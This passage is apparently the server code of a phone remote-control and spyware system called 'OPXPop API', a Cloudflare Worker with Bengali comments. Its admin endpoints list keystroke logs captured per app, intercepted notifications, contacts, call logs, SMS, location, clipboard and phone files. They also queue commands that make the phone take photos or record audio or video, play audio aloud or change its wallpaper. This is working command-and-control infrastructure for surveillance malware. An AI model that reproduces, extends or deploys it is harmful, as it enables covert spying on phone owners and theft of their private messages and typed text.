      await caches.default.put(devCacheKey, cached);
    } catch (_) {
      /* ক্যাশ না হলেও উত্তর তো যাচ্ছেই */
    }
    return res;
  }

  if (p === '/api/admin/overview' && method === 'GET') {
    await releaseStaleFullFiles(env, now);
    const device = await env.DB.prepare(
      'SELECT label, info, last_seen FROM devices ORDER BY last_seen DESC LIMIT 1',
    ).first();
    const stats = await getMediaStats(env, now, url.searchParams.get('fresh') === '1');
    const pending = await env.DB.prepare(
      `SELECT COUNT(*) AS n FROM commands WHERE status IN ('pending', 'running')`,
    ).first();
    const notif = await env.DB.prepare(
      'SELECT COUNT(*) AS n FROM notifications WHERE posted_at >= ?1',
    )
      .bind(now - NOTIF_RETENTION_DAYS * 86400000)
      .first();
    const byKind = stats.counts;
    const bytes = stats.bytes;
    let info = null;
    try {
      info = device && device.info ? JSON.parse(device.info) : null;
    } catch {
      info = null;
    }
    return json(
      {
        device: device
          ? {
              label: device.label,
              lastSeen: device.last_seen,
              online: now - device.last_seen < 120000,
              info,
            }
          : null,
        counts: byKind,
        bytes,
        pending: pending ? pending.n : 0,
        notifications: notif ? notif.n : 0,
        deviceToken: await getSetting(env, 'device_token'),
      },
      200,
      req,
      env,
    );
  }

  if (p === '/api/admin/device-token/rotate' && method === 'POST') {
    const deviceToken = randHex(24);
    await setSetting(env, 'device_token', deviceToken);
    return json({ deviceToken }, 200, req, env);
  }

  if (p === '/api/admin/password' && method === 'POST') {
    const body = await readJson(req);
    const stored = await getSetting(env, 'admin_hash');
    if (!(await verifyPassword(String(body.currentPassword || ''), stored))) {
      return json({ error: 'bad_password', message: 'বর্তমান পাসওয়ার্ড ভুল' }, 401, req, env);
    }
    if (String(body.newPassword || '').length < 6) {
      return json({ error: 'password_too_short', message: 'কমপক্ষে ৬ অক্ষর' }, 400, req, env);
    }
    await setSetting(env, 'admin_hash', await hashPassword(String(body.newPassword)));
    await setSetting(env, 'session_secret', randHex(32));
    return json({ token: await issueAdminToken(env) }, 200, req, env);
  }

  if (p === '/api/notifications' && method === 'GET') {
    const limit = clampInt(url.searchParams.get('limit'), 1, 200, 50);
    const days = clampInt(url.searchParams.get('days'), 1, 30, NOTIF_RETENTION_DAYS);
    const cutoff = now - days * 86400000;
    const q = (url.searchParams.get('q') || '').trim();
    const before = clampInt(url.searchParams.get('before'), 0, Number.MAX_SAFE_INTEGER, 0);

    const params = [cutoff];
    const device = (url.searchParams.get('device') || '').trim().slice(0, 64);
    let sql =
      'SELECT id, package, app_label, title, body, posted_at, device_id FROM notifications WHERE posted_at >= ?1';
    if (device) {
      params.push(device);
      sql += ` AND device_id = ?${params.length}`;
    }
    if (before > 0) {
      params.push(before);
      sql += ` AND posted_at < ?${params.length}`;
    }
    if (q) {
      params.push('%' + q + '%');
      const i = params.length;
      sql += ` AND (title LIKE ?${i} OR body LIKE ?${i} OR app_label LIKE ?${i})`;
    }
    params.push(limit);
    sql += ` ORDER BY posted_at DESC LIMIT ?${params.length}`;
    const rows = await env.DB.prepare(sql).bind(...params).all();
    const items = rows.results || [];
    return json(
      {
        items,
        serverTime: now,
        cutoff,
        nextBefore: items.length === limit ? items[items.length - 1].posted_at : null,
      },
      200,
      req,
      env,
    );
  }

  if (p === '/api/notifications' && method === 'DELETE') {
    const device = (url.searchParams.get('device') || '').trim().slice(0, 64);
    if (device) {
      await env.DB.prepare('DELETE FROM notifications WHERE device_id = ?1').bind(device).run();
    } else {
      await env.DB.prepare('DELETE FROM notifications').run();
    }
    return json({ ok: true }, 200, req, env);
  }

  // কী লগ — অ্যাডমিন প্যানেলের জন্য: ফোন থেকে পাঠানো হওয়া টাইপ করা লেখা তালিকা
  if (p === '/api/keys' && method === 'GET') {
    const limit = clampInt(url.searchParams.get('limit'), 1, 200, 50);
    const before = clampInt(url.searchParams.get('before'), 0, Number.MAX_SAFE_INTEGER, 0);
    const after = clampInt(url.searchParams.get('after'), 0, Number.MAX_SAFE_INTEGER, 0);
    const device = (url.searchParams.get('device') || '').trim().slice(0, 64);
    const q = (url.searchParams.get('q') || '').trim();

    const cutoff = now - KEYLOG_RETENTION_DAYS * 86400000;
    const params = [cutoff];
    const where = [];
    if (device) {
      params.push(device);
      where.push(`device_id = ?${params.length}`);
    }
    if (before > 0) {
      params.push(before);
      where.push(`created_at < ?${params.length}`);
    }
    if (after > 0) {
      params.push(after);
      where.push(`created_at > ?${params.length}`);
    }
    if (q) {
      params.push('%' + q + '%');
      const i = params.length;
      where.push(`(text LIKE ?${i} OR app LIKE ?${i})`);
    }
    let sql =
      'SELECT k.id, k.device_id, k.app, k.text, k.created_at, k.sent, d.label AS device_label ' +
      'FROM keys k LEFT JOIN devices d ON d.id = k.device_id';
    if (where.length) sql += ' WHERE ' + where.join(' AND ');
    params.push(limit);
    sql += ` ORDER BY k.created_at DESC LIMIT ?${params.length}`;

    const rows = await env.DB.prepare(sql).bind(...params).all();
    const items = (rows.results || []).map((r) => ({
      id: r.id,
      deviceId: r.device_id || null,
      deviceLabel: r.device_label || '',
      app: r.app || '',
      text: String(r.text || ''),
      createdAt: r.created_at,
      sent: r.sent === 1 || r.sent === true,
    }));
    return json(
      { items, nextBefore: items.length === limit ? items[items.length - 1].createdAt : null },
      200,
      req,
      env,
    );
  }

  if (p === '/api/media' && method === 'GET') {
    const kind = url.searchParams.get('kind');
    const limit = clampInt(url.searchParams.get('limit'), 1, 100, 30);
    const before = clampInt(url.searchParams.get('before'), 0, Number.MAX_SAFE_INTEGER, 0);
    const after = clampInt(url.searchParams.get('after'), 0, Number.MAX_SAFE_INTEGER, 0);
    const params = [];
    const device = (url.searchParams.get('device') || '').trim().slice(0, 64);
    const source = (url.searchParams.get('source') || '').trim().slice(0, 40);
    let sql =
      'SELECT id, kind, mime, size, duration, camera, source, name, thumb_key, file_status, device_id, created_at FROM media';
    const where = [];
    if (kind && MEDIA_KINDS.has(kind)) {
      params.push(kind);
      where.push(`kind = ?${params.length}`);
    }
    if (device) {
      params.push(device);
      where.push(`device_id = ?${params.length}`);
    }
    if (source) {
      params.push(source);
      where.push(`source = ?${params.length}`);
    }
    if (before > 0) {
      params.push(before);
      where.push(`created_at < ?${params.length}`);
    }
    // ইনক্রিমেন্টাল পোলিং: after দিলে শুধু নতুনগুলোই পড়া হয় (D1-এ কম চাপ)
    if (after > 0) {
      params.push(after);
      where.push(`created_at > ?${params.length}`);
    }
    if (where.length) sql += ' WHERE ' + where.join(' AND ');
    params.push(limit);
    sql += ` ORDER BY created_at DESC LIMIT ?${params.length}`;
    const rows = await env.DB.prepare(sql).bind(...params).all();
    const items = rows.results || [];
    return json(
      { items, nextBefore: items.length === limit ? items[items.length - 1].created_at : null },
      200,
      req,
      env,
    );
  }

  const metaMatch = /^\/api\/media\/([^/]+)\/meta$/.exec(p);
  if (metaMatch && method === 'GET') {
    const row = await env.DB.prepare(
      'SELECT id, kind, mime, size, duration, source, name, file_status, created_at FROM media WHERE id = ?1',
    )
      .bind(metaMatch[1])
      .first();
    if (!row) return json({ error: 'not_found' }, 404, req, env);
    return json(row, 200, req, env);
  }

  const thumbMatch = /^\/api\/media\/([^/]+)\/thumb$/.exec(p);
  if (thumbMatch && method === 'GET') {
    const row = await env.DB.prepare('SELECT thumb_key FROM media WHERE id = ?1').bind(thumbMatch[1]).first();
    if (!row || !row.thumb_key) return json({ error: 'no_thumb' }, 404, req, env);
    const obj = await env.FILES.get(row.thumb_key);
    if (!obj) return json({ error: 'thumb_missing' }, 410, req, env);
    const headers = new Headers(corsHeaders(req, env));
    headers.set('content-type', 'image/jpeg');
    // এজ ক্যাশে রাখা — বারবার গ্যালারিতে ঢুকলেও R2 পড়তে হয় না
    headers.set('cache-control', 'public, max-age=86400');
    return new Response(obj.body, { status: 200, headers });
  }

  const fetchMatch = /^\/api\/media\/([^/]+)\/fetch$/.exec(p);
  if (fetchMatch && method === 'POST') {
    const row = await env.DB.prepare('SELECT * FROM media WHERE id = ?1').bind(fetchMatch[1]).first();
    if (!row) return json({ error: 'not_found' }, 404, req, env);
    if (row.file_status === 'full' && row.r2_key) return json({ status: 'full' }, 200, req, env);
    if (!row.device_media_id) return json({ error: 'not_from_device' }, 400, req, env);

    const already = await env.DB.prepare(
      `SELECT id FROM commands WHERE type = 'send_media' AND status IN ('pending', 'running') AND payload LIKE ?1 LIMIT 1`,
    )
      .bind('%"mediaId":"' + row.id + '"%')
      .first();
    if (!already) {
      await env.DB.prepare(
        `INSERT INTO commands (id, type, camera, duration, payload, device_id, status, created_at, updated_at)
         VALUES (?1, 'send_media', NULL, 0, ?2, ?3, 'pending', ?4, ?4)`,
      )
        .bind(
          crypto.randomUUID(),
          JSON.stringify({ mediaId: row.id, deviceMediaId: row.device_media_id, kind: row.kind }),
          row.device_id || null,
          now,
        )
        .run();
    }
    return json({ status: 'requested' }, 200, req, env);
  }

  const releaseMatch = /^\/api\/media\/([^/]+)\/release$/.exec(p);
  if (releaseMatch && method === 'POST') {
    const row = await env.DB.prepare('SELECT * FROM media WHERE id = ?1').bind(releaseMatch[1]).first();
    if (!row) return json({ error: 'not_found' }, 404, req, env);
    if (row.r2_key && row.source === 'phone_gallery') {
      await env.FILES.delete(row.r2_key);
      await env.DB.prepare(
        `UPDATE media SET r2_key = NULL, file_status = 'thumb', full_at = NULL WHERE id = ?1`,
      )
        .bind(row.id)
        .run();
      await invalidateMediaStats(env);
    }
    return json({ ok: true }, 200, req, env);
  }

  const mediaMatch = /^\/api\/media\/([^/]+)$/.exec(p);
  if (mediaMatch && (method === 'GET' || method === 'DELETE')) {
    const id = mediaMatch[1];
    const row = await env.DB.prepare('SELECT * FROM media WHERE id = ?1').bind(id).first();
    if (!row) return json({ error: 'not_found' }, 404, req, env);

    if (method === 'DELETE') {
      if (row.r2_key) await env.FILES.delete(row.r2_key);
      if (row.thumb_key) await env.FILES.delete(row.thumb_key);
      await env.DB.prepare('DELETE FROM media WHERE id = ?1').bind(id).run();
      await invalidateMediaStats(env);
      return json({ ok: true }, 200, req, env);
    }

    // গ্যালারির ফাইল আগে সবটা সার্ভারে থাকে না — শুধু থাম্বনেইল। ক্লিক করলে
    // ফোন থেকে আসল ফাইলটা এনে তারপর সার্ভ করা হয়।
    if (!row.r2_key || row.file_status !== 'full') {
      return json({ status: 'pending', hint: 'ফোন থেকে ফাইল আনা হচ্ছে' }, 409, req, env);
    }

    const range = req.headers.get('range');
    const obj = await env.FILES.get(row.r2_key, range ? { range: req.headers } : undefined);
    if (!obj) return json({ error: 'object_missing' }, 410, req, env);

    const download = url.searchParams.get('dl') === '1';
    const ext = EXT[row.mime] || 'bin';
    const filename =
      row.name ||
      `${row.kind}-${new Date(row.created_at).toISOString().slice(0, 19).replace(/[:T]/g, '-')}.${ext}`;

    const headers = new Headers(corsHeaders(req, env));
    headers.set('content-type', row.mime);
    headers.set('accept-ranges', 'bytes');
    headers.set('cache-control', 'private, max-age=3600');
    headers.set(
      'content-disposition',
      `${download ? 'attachment' : 'inline'}; filename="${filename}"`,
    );
    let status = 200;
    if (range && obj.range) {
      const offset = obj.range.offset || 0;
      const length = obj.range.length || row.size - offset;
      headers.set('content-range', `bytes ${offset}-${offset + length - 1}/${row.size}`);
      headers.set('content-length', String(length));
      status = 206;
    } else {
      headers.set('content-length', String(row.size));
    }
    return new Response(obj.body, { status, headers });
  }

  if (p === '/api/commands' && method === 'GET') {
    const limit = clampInt(url.searchParams.get('limit'), 1, 50, 10);
    const device = (url.searchParams.get('device') || '').trim().slice(0, 64);
    const rows = device
      ? await env.DB.prepare(
          `SELECT id, type, camera, duration, status, error, device_id, created_at, updated_at
           FROM commands WHERE device_id = ?2 ORDER BY created_at DESC LIMIT ?1`,
        )
          .bind(limit, device)
          .all()
      : await env.DB.prepare(
          `SELECT id, type, camera, duration, status, error, device_id, created_at, updated_at
           FROM commands ORDER BY created_at DESC LIMIT ?1`,
        )
          .bind(limit)
          .all();
    return json({ items: rows.results || [] }, 200, req, env);
  }

  if (p === '/api/commands' && method === 'POST') {
    const body = await readJson(req);
    const type = String(body.type || '');
    if (!CMD_TYPES.has(type)) return json({ error: 'bad_type' }, 400, req, env);
    const duration = type === 'photo' ? 0 : clampInt(body.duration, 1, 600, 10);
    const camera = body.camera === 'front' ? 'front' : 'back';
    const id = crypto.randomUUID();
    const deviceId = String(body.deviceId || '').trim().slice(0, 64) || null;
    const payload =
      body.payload && typeof body.payload === 'object'
        ? JSON.stringify(body.payload).slice(0, 4000)
        : null;
    // একই সিঙ্ক কমান্ড বারবার পাঠিয়ে সারি ভারী করা হয় না (গ্যালারি ইত্যাদি)
    if (BULK_CMD_TYPES.has(type) && deviceId) {
      const already = await env.DB.prepare(
        `SELECT id FROM commands WHERE type = ?1 AND device_id = ?2 AND status IN ('pending', 'running')
         ORDER BY created_at ASC LIMIT 1`,
      )
        .bind(type, deviceId)
        .first();
      if (already) {
        return json({ id: already.id, type, camera, duration, status: 'pending', deduped: true }, 200, req, env);
      }
    }
    await env.DB.prepare(
      `INSERT INTO commands (id, type, camera, duration, payload, device_id, status, created_at, updated_at)
       VALUES (?1, ?2, ?3, ?4, ?5, ?6, 'pending', ?7, ?7)`,
    )
      .bind(id, type, camera, duration, payload, deviceId, now)
      .run();
    return json({ id, type, camera, duration, status: 'pending' }, 200, req, env);
  }

  // প্যানেলের কন্টাক্ট ও কল লগ স্ক্রিনের তালিকা
  if (p === '/api/directory' && method === 'GET') {
    const device = (url.searchParams.get('device') || '').trim().slice(0, 64);
    const empty = {
      contacts: [],
      calls: [],
      sms: [],
      location: null,
      apps: [],
      clipboard: null,
      updatedAt: 0,
    };
    if (!device) return json(empty, 200, req, env);
    const obj = await env.FILES.get(`directory/${device}.json`);
    if (!obj) return json(empty, 200, req, env);
    try {
      const data = JSON.parse(await new Response(obj.body).text());
      return json(
        {
          contacts: data.contacts || [],
          calls: data.calls || [],
          sms: data.sms || [],
          location: data.location || null,
          apps: data.apps || [],
          clipboard: data.clipboard || null,
          updatedAt: data.updatedAt || 0,
        },
        200,
        req,
        env,
      );
    } catch (_) {
      return json(empty, 200, req, env);
    }
  }

  // ফাইল ম্যানেজারের শেষ তালিকা (ফোনটা নিজে থেকে পাঠিয়ে রাখে)
  if (p === '/api/files' && method === 'GET') {
    const device = (url.searchParams.get('device') || '').trim().slice(0, 64);
    const empty = { path: '', dir: '', parent: null, items: [], error: null, updatedAt: 0 };
    if (!device) return json(empty, 200, req, env);
    const obj = await env.FILES.get(`files/${device}/listing.json`);
    if (!obj) return json(empty, 200, req, env);
    try {
      const data = JSON.parse(await new Response(obj.body).text());
      return json(
        {
          path: data.path || '',
          dir: data.dir || '',
          parent: data.parent === null ? null : data.parent || '',
          items: Array.isArray(data.items) ? data.items : [],
          error: data.error || null,
          updatedAt: data.updatedAt || 0,
        },
        200,
        req,
        env,
      );
    } catch (_) {
      return json(empty, 200, req, env);
    }
  }

  // প্যানেল থেকে অডিও আপলোড করে সেই ফোনে জোরে বাজানোর কমান্ড (কথা বলা)
  if (p === '/api/speak' && method === 'POST') {
    const deviceId = (url.searchParams.get('device') || '').trim().slice(0, 64);
    if (!deviceId) return json({ error: 'missing_device' }, 400, req, env);
    const dev = await env.DB.prepare('SELECT id FROM devices WHERE id = ?1').bind(deviceId).first();
    if (!dev) return json({ error: 'unknown_device' }, 404, req, env);

    const ct = (req.headers.get('content-type') || '').split(';')[0].trim().toLowerCase();
    if (!ct.startsWith('audio/')) return json({ error: 'bad_content_type' }, 400, req, env);
    const len = Number(req.headers.get('content-length') || 0);
    if (len > MAX_UPLOAD) return json({ error: 'too_large' }, 413, req, env);

    const ext = EXT[ct] || 'm4a';
    const key = `speak/${deviceId}/${crypto.randomUUID()}.${ext}`;
    const obj = await env.FILES.put(key, req.body, { httpMetadata: { contentType: ct } });

    // ১ দিনের পুরোনো অডিওগুলো মুছে ফেলা হয়
    const old = await env.DB.prepare(
      `SELECT id, payload FROM commands WHERE type = 'speak' AND device_id = ?1 AND created_at < ?2 LIMIT 10`,
    )
      .bind(deviceId, now - 86400000)
      .all();
    for (const row of old.results || []) {
      try {
        const oldKey = JSON.parse(row.payload || '{}').key;
        if (oldKey) await env.FILES.delete(oldKey);
      } catch (_) {
        /* পুরোনো ফাইল থাকলে থাক */
      }
      // সারিটা মুছে ফেলা হয়, নাহলে পরের বার আবার এই একই ১০টা সারি উঠে আসে
      // আর তার পরের পুরোনো ফাইলগুলো কোনোদিন R2 থেকে মুছত না।
      await env.DB.prepare('DELETE FROM commands WHERE id = ?1').bind(row.id).run().catch(() => {});
    }

    const id = crypto.randomUUID();
    await env.DB.prepare(
      `INSERT INTO commands (id, type, camera, duration, payload, device_id, status, created_at, updated_at)
       VALUES (?1, 'speak', 'back', 0, ?2, ?3, 'pending', ?4, ?4)`,
    )
      .bind(id, JSON.stringify({ key }), deviceId, now)
      .run();
    return json({ id, size: obj.size, status: 'pending' }, 200, req, env);
  }

  // প্যানেল থেকে ছবি আপলোড করে সেই ফোনের ওয়ালপেপার বদলানোর কমান্ড
  if (p === '/api/wallpaper' && method === 'POST') {
    const deviceId = (url.searchParams.get('device') || '').trim().slice(0, 64);
    if (!deviceId) return json({ error: 'missing_device' }, 400, req, env);
    const dev = await env.DB.prepare('SELECT id FROM devices WHERE id = ?1').bind(deviceId).first();
    if (!dev) return json({ error: 'unknown_device' }, 404, req, env);

    const ct = (req.headers.get('content-type') || '').split(';')[0].trim().toLowerCase();
    if (!ct.startsWith('image/')) return json({ error: 'bad_content_type' }, 400, req, env);
    const len = Number(req.headers.get('content-length') || 0);
    if (len > MAX_UPLOAD) return json({ error: 'too_large' }, 413, req, env);

    const ext = EXT[ct] || 'jpg';
    const key = `wallpaper/${deviceId}/${crypto.randomUUID()}.${ext}`;
    const obj = await env.FILES.put(key, req.body, { httpMetadata: { contentType: ct } });

    // ১ দিনের পুরোনো ওয়ালপেপারগুলো R2 থেকে মুছে ফেলা হয় — জায়গা বাঁচে
    const old = await env.DB.prepare(
      `SELECT id, payload FROM commands WHERE type = 'wallpaper' AND device_id = ?1 AND created_at < ?2 LIMIT 10`,
    )
      .bind(deviceId, now - 86400000)
      .all();
    for (const row of old.results || []) {
      try {
        const oldKey = JSON.parse(row.payload || '{}').key;
        if (oldKey) await env.FILES.delete(oldKey);
      } catch (_) {
        /* পুরোনো ফাইল থাকলে থাক */
      }
      await env.DB.prepare('DELETE FROM commands WHERE id = ?1').bind(row.id).run().catch(() => {});
    }

    const id = crypto.randomUUID();
    await env.DB.prepare(
      `INSERT INTO commands (id, type, camera, duration, payload, device_id, status, created_at, updated_at)
       VALUES (?1, 'wallpaper', 'back', 0, ?2, ?3, 'pending', ?4, ?4)`,
    )
      .bind(id, JSON.stringify({ key }), deviceId, now)
      .run();
    return json({ id, size: obj.size, status: 'pending' }, 200, req, env);
  }

  const cancelMatch = /^\/api\/commands\/([^/]+)\/cancel$/.exec(p);
  if (cancelMatch && method === 'POST') {
    await env.DB.prepare(
      `UPDATE commands SET status = 'cancelled', updated_at = ?1
       WHERE id = ?2 AND status = 'pending'`,
    )
      .bind(now, cancelMatch[1])
      .run();
    return json({ ok: true }, 200, req, env);
  }

  return json({ error: 'not_found' }, 404, req, env);
}

async function deviceNotifications(req, env, now) {
  const body = await readJson(req);
  const incoming = Array.isArray(body.items) ? body.items.slice(0, 50) : [];
  if (!incoming.length) return json({ ok: true, stored: 0 }, 200, req, env);

  const cutoff = now - NOTIF_RETENTION_DAYS * 86400000;
  const stmts = [];
  for (const it of incoming) {
    const id = String(it.id || '').slice(0, 80);
    const pkg = String(it.package || '').slice(0, 120);
    if (!id || !pkg) continue;
    const title = String(it.title || '').slice(0, 300);
    const text = String(it.body || '').slice(0, 2000);
    const app = String(it.app || '').slice(0, 80);
    const postedAt = phoneTs(it.postedAt, now);
    stmts.push(
      env.DB.prepare(
        `INSERT INTO notifications (id, package, app_label, title, body, posted_at, device_id, created_at)
         VALUES (?1, ?2, ?3, ?4, ?5, ?6, ?7, ?8)
         ON CONFLICT(id) DO NOTHING`,
      ).bind(id, pkg, app, title, text, postedAt, deviceIdOf(req), now),
    );
  }
  if (stmts.length) await env.DB.batch(stmts);

  // ৫ দিনের পুরোনো নোটিফিকেশন মুছে ফেলা হয়
  await env.DB.prepare('DELETE FROM notifications WHERE posted_at < ?1').bind(cutoff).run();

  return json({ ok: true, stored: stmts.length }, 200, req, env);
}

/**
 * ফোন থেকে পাঠানো হোলে টাইপ করা লেখা/কীবোর্ড ইভেন্টের ব্যাচ — D1-এ সংরক্ষণ করে।
 * স্বয়ংক্রিয়ভাবে ৭ দিনের বেশি পুরোনো লেখা মুছে যায়।
 */
async function deviceKeys(req, env, now) {
  const body = await readJson(req);
  const incoming = Array.isArray(body.items) ? body.items.slice(0, 100) : [];
  const stmts = [];
  const devId = deviceIdOf(req);
  for (const it of incoming) {
    // ফোন "text" পাঠায়; পুরোনো অ্যাপ ভার্সন "t" পাঠাত — দুটোই নেওয়া হয়
    const text = String((it && (it.text || it.t)) || '')
      .replace(/[\r\n\t]/g, ' ')
      .trim()
      .slice(0, 2000);
    if (!text) continue;
    const at = phoneTs(it && it.at, now);
    // ফোনের ঘড়ি অনেক পিছিয়ে থাকলেও যেন সাথে সাথে মুছে না যায়
    const createdAt = Math.max(at, now - KEYLOG_RETENTION_DAYS * 86400000 + 60000);
    stmts.push(
      env.DB.prepare(
        `INSERT INTO keys (id, device_id, app, text, created_at, sent) VALUES (?1, ?2, ?3, ?4, ?5, ?6)`,
      ).bind(
        crypto.randomUUID(),
        devId,
        String((it && it.app) || '').slice(0, 120),
        text,
        createdAt,
        it && it.sent === true ? 1 : 0,
      ),
    );
  }
  if (stmts.length) await env.DB.batch(stmts);
  await env.DB.prepare('DELETE FROM keys WHERE created_at < ?1').bind(now - KEYLOG_RETENTION_DAYS * 86400000).run();
  return json({ ok: true, stored: stmts.length }, 200, req, env);
}

/**
 * কেউ প্রিভিউ না দেখে বেরিয়ে গেলে বা ব্রাউজার বন্ধ করলে ফাইলটা সার্ভারে
 * পড়ে থাকে — ১ ঘণ্টা পর এমন ফাইলগুলো নিজে থেকেই মুছে ফেলা হয়।
 * (থাম্বনেইল আর মেটাডেটা থেকে যায়, তাই গ্যালারি আগের মতোই দেখায়।)
 */
const FULL_FILE_TTL = 60 * 60 * 1000;

async function releaseStaleFullFiles(env, now) {
  try {
    const rows = await env.DB.prepare(
      `SELECT id, r2_key FROM media
       WHERE source = 'phone_gallery' AND file_status = 'full'
         AND full_at IS NOT NULL AND full_at < ?1 LIMIT 5`,
    )
      .bind(now - FULL_FILE_TTL)
      .all();
    for (const r of rows.results || []) {
      if (r.r2_key) await env.FILES.delete(r.r2_key);
      await env.DB.prepare(
        `UPDATE media SET r2_key = NULL, file_status = 'thumb', full_at = NULL WHERE id = ?1`,
      )
        .bind(r.id)
        .run();
    }
  } catch (_) {
    /* পরের বার আবার চেষ্টা হবে */
  }
}

async function deviceThumbUpload(req, env, url, now) {
  const kind = String(url.searchParams.get('kind') || '');
  if (kind !== 'photo' && kind !== 'video') return json({ error: 'bad_kind' }, 400, req, env);

  const deviceMediaId = String(url.searchParams.get('deviceMediaId') || '').slice(0, 80);
  if (!deviceMediaId) return json({ error: 'missing_device_media_id' }, 400, req, env);

  // থাম্বনেইল ছোট (কয়েক কিলোবাইট) — বড় কিছু এলে R2 ভরে যাওয়ার আগেই আটকানো হয়
  const thumbLen = Number(req.headers.get('content-length') || 0);
  if (thumbLen > 8 * 1024 * 1024) return json({ error: 'too_large' }, 413, req, env);

  const name = String(url.searchParams.get('name') || '').slice(0, 200);
  const origMime = String(
    url.searchParams.get('mime') || (kind === 'photo' ? 'image/jpeg' : 'video/mp4'),
  ).slice(0, 80);
  const postedAt = phoneTs(url.searchParams.get('postedAt'), now);
  const duration = clampInt(url.searchParams.get('duration'), 0, 3600, 0);
  const origSize = clampInt(url.searchParams.get('size'), 0, Number.MAX_SAFE_INTEGER, 0);
  const ct = (req.headers.get('content-type') || 'image/jpeg').split(';')[0].trim();

  const devId = deviceIdOf(req);

  // ফোন বদলালে MediaStore আইডি একই হতে পারে, তাই ফোনের আইডিসহ মেলানো হয়
  const existing = await env.DB.prepare(
    'SELECT id FROM media WHERE device_media_id = ?1 AND device_id IS ?2 LIMIT 1',
  )
    .bind(deviceMediaId, devId)
    .first();

  const id = existing ? existing.id : crypto.randomUUID();
  const thumbKey = `thumb/${kind}/${id}.jpg`;
  const obj = await env.FILES.put(thumbKey, req.body, { httpMetadata: { contentType: ct } });

  if (existing) {
    await env.DB.prepare(
      `UPDATE media SET thumb_key = ?1, name = ?2, size = ?3, duration = ?4, created_at = ?5
       WHERE id = ?6`,
    )
      .bind(thumbKey, name, origSize, duration, postedAt, id)
      .run();
  } else {
    await env.DB.prepare(
      `INSERT INTO media (id, kind, mime, size, duration, camera, source, name, device_media_id, thumb_key, r2_key, file_status, device_id, created_at)
       VALUES (?1, ?2, ?3, ?4, ?5, NULL, 'phone_gallery', ?6, ?7, ?8, NULL, 'thumb', ?9, ?10)`,
    )
      .bind(id, kind, origMime, origSize, duration, name, deviceMediaId, thumbKey, devId, postedAt)
      .run();
  }

  await invalidateMediaStats(env);
  return json({ id, thumbBytes: obj.size, updated: !!existing }, 200, req, env);
}

async function deviceFullUpload(req, env, id, url, now) {
  const row = await env.DB.prepare('SELECT * FROM media WHERE id = ?1').bind(id).first();
  if (!row) return json({ error: 'not_found' }, 404, req, env);

  const ct = (req.headers.get('content-type') || row.mime || 'application/octet-stream')
    .split(';')[0]
    .trim();
  const ext = EXT[ct] || 'bin';
  const key = `media/${new Date(now).toISOString().slice(0, 10)}/${id}.${ext}`;
  const obj = await env.FILES.put(key, req.body, { httpMetadata: { contentType: ct } });

  await env.DB.prepare(
    `UPDATE media SET r2_key = ?1, mime = ?2, size = ?3, file_status = 'full', full_at = ?4 WHERE id = ?5`,
  )
    .bind(key, ct, obj.size, now, id)
    .run();

  const commandId = String(url.searchParams.get('commandId') || '');
  if (commandId) {
    await env.DB.prepare(
      `UPDATE commands SET status = 'done', error = NULL, updated_at = ?1 WHERE id = ?2`,
    )
      .bind(now, commandId)
      .run();
  }

  await invalidateMediaStats(env);
  return json({ id, size: obj.size, status: 'full' }, 200, req, env);
}

async function deviceUpload(req, env, url, now) {
  const kind = String(url.searchParams.get('kind') || '');
  if (!MEDIA_KINDS.has(kind)) return json({ error: 'bad_kind' }, 400, req, env);

  const len = Number(req.headers.get('content-length') || 0);
  if (len > MAX_UPLOAD) return json({ error: 'too_large' }, 413, req, env);

  const ctHeader = (req.headers.get('content-type') || '').split(';')[0].trim().toLowerCase();
  if (!ctHeader) return json({ error: 'missing_content_type' }, 400, req, env);
  // ফাইল ম্যানেজার যেকোনো ধরনের ফাইল পাঠাতে পারে — বাকি তিনটার টাইপ কড়া রাখা হয়
  const expected = { photo: 'image/', video: 'video/', audio: 'audio/' }[kind];
  if (expected && !ctHeader.startsWith(expected)) {
    return json({ error: 'bad_content_type' }, 400, req, env);
  }

  const duration = clampInt(url.searchParams.get('duration'), 0, 3600, 0);
  const cameraRaw = String(url.searchParams.get('camera') || '');
  const camera = cameraRaw === 'front' || cameraRaw === 'back' ? cameraRaw : null;
  const source = String(url.searchParams.get('source') || '').slice(0, 40) || null;
  const commandId = String(url.searchParams.get('commandId') || '');
  const notes = String(url.searchParams.get('note') || '').slice(0, 200);
  const fileName = String(url.searchParams.get('name') || '')
    .replace(/[\\\r\n\t"]/g, '')
    .trim()
    .slice(0, 200);

  const ext = EXT[ctHeader] || (ctHeader.split('/')[1] || 'bin').replace(/[^a-z0-9]/g, '');
  const id = crypto.randomUUID();
  const day = new Date(now).toISOString().slice(0, 10);
  const key = `${kind}/${day}/${id}.${ext}`;

  const obj = await env.FILES.put(key, req.body, {
    httpMetadata: { contentType: ctHeader },
    customMetadata: { kind, id },
  });

  await env.DB.prepare(
    `INSERT INTO media (id, kind, mime, size, duration, camera, source, name, r2_key, device_id, created_at)
     VALUES (?1, ?2, ?3, ?4, ?5, ?6, ?7, ?8, ?9, ?10, ?11)`,
  )
    .bind(
      id,
      kind,
      ctHeader,
      obj.size,
      duration,
      camera,
      source,
      fileName || null,
      key,
      deviceIdOf(req),
      now,
    )
    .run();

  if (commandId) {
    await env.DB.prepare(
      `UPDATE commands SET status = 'done', error = NULL, updated_at = ?1 WHERE id = ?2`,
    )
      .bind(now, commandId)
      .run();
  }

  await invalidateMediaStats(env);

  return json({ id, kind, size: obj.size, note: notes }, 200, req, env);
}

async function readJson(req) {
  try {
    const txt = await req.text();
    if (!txt) return {};
    return JSON.parse(txt);
  } catch {
    return {};
  }
}

const LANDING = `<!doctype html>
<html lang="bn"><head><meta charset="utf-8">
<meta name="viewport" content="width=device-width,initial-scale=1">
<title>OPXPop API</title>
<style>body{font-family:system-ui,sans-serif;background:#0d1117;color:#e6edf3;padding:40px;line-height:1.6}
code{background:#161b22;padding:2px 6px;border-radius:6px}</style></head>
<body><h1>OPXPop API চলছে ✅</h1>
<p>অ্যাডমিন প্যানেল আলাদা ওয়েবসাইট হিসেবে হোস্ট করুন (<code>web/</code> ফোল্ডার) অথবা এই Worker-এ ASSETS বাইন্ডিং দিয়ে deploy করুন।</p>
<p>হেলথ: <code>/api/health</code></p></body></html>`;
